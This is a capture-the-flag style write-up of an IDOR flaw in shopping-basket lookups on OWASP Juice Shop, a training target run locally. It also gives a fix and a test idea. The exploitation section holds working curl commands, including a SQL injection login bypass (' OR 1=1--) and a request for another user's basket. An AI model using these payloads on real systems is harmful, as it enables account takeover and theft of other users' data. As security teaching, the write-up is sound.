# 2 — Broken Access Control: IDOR on shopping baskets

| | |
|---|---|
| **Target** | OWASP Juice Shop v17.1.1 — `http://localhost:3000` |
| **OWASP Top 10 (2021)** | A01:2021 — Broken Access Control |
| **Juice Shop challenge** | View Basket (difficulty 2) |
| **Status** | Verified `solved` via `/api/Challenges` |

## Vulnerability

`GET /rest/basket/:id` returns the basket for the `:id` in the URL. The server
checks that the request carries a *valid* JWT, but never checks that the basket
**belongs to the authenticated user**. This is an Insecure Direct Object
Reference (IDOR): authorization is missing at the object level.

## Exploitation

Authenticate as any user (here, the admin, whose own basket id is `1`), then
request a different basket id:

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}' \
  | python -c "import sys,json;print(json.load(sys.stdin)['authentication']['token'])")

curl -s http://localhost:3000/rest/basket/2 -H "Authorization: Bearer $TOKEN"
```

**Observed:** HTTP 200 returning basket `id: 2` with `UserId: 2` and its
products — another user's basket, read with our own token.

## Impact

Any authenticated user can enumerate `:id` values and read every other user's
basket contents. Horizontal privilege escalation / data leak across accounts.

## Root cause

Authentication present, **authorization absent**: the handler trusts the id in
the URL instead of binding the query to the token's user.

## Fix

Scope the lookup to the authenticated user, and reject mismatches:

```js
// derive the owner from the token, not the URL
const basket = await Basket.findOne({ where: { id: req.params.id } });
if (!basket || basket.UserId !== req.user.id) {
  return res.status(403).json({ error: 'Forbidden' });
}
```

## Regression test idea

Seed two users with baskets, log in as user A, request user B's basket id, and
assert **403**. Add the same check for order and address endpoints — IDOR bugs
travel in packs, so test the whole class, not one endpoint.
